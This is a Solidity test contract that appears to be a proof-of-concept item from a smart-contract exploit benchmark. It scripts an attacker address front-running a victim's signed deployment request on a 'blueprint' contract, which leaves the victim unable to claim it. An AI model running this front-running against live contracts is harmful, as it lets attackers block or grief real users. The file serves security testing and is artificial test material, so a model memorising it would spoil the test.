// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_397_L06_r1 is ExhibitHarness {
    bytes32 pid1;
    bytes32 pid2;
    bytes32 req1;
    bytes32 req2;
    address victim;
    address attacker;

    function _createRequest(bytes32 pid, string memory prop, string memory url) internal returns (bytes32) {
        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(signer);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";
        pid1 = keccak256("proj1");
        pid2 = keccak256("proj2");
        req1 = _createRequest(pid1, prop, url);
        req2 = _createRequest(pid2, prop, url);

        // Probe 1: victim legitimately picks up request 1
        vm.prank(victim);
        bool okBefore = _probe(
            "pickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        // Attacker front-runs and claims request 2
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe 2: victim tries to pick up request 2, now blocked
        vm.prank(victim);
        bool okAfter = _probe(
            "pickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "victim pickup should be blocked by front-run");
    }
}
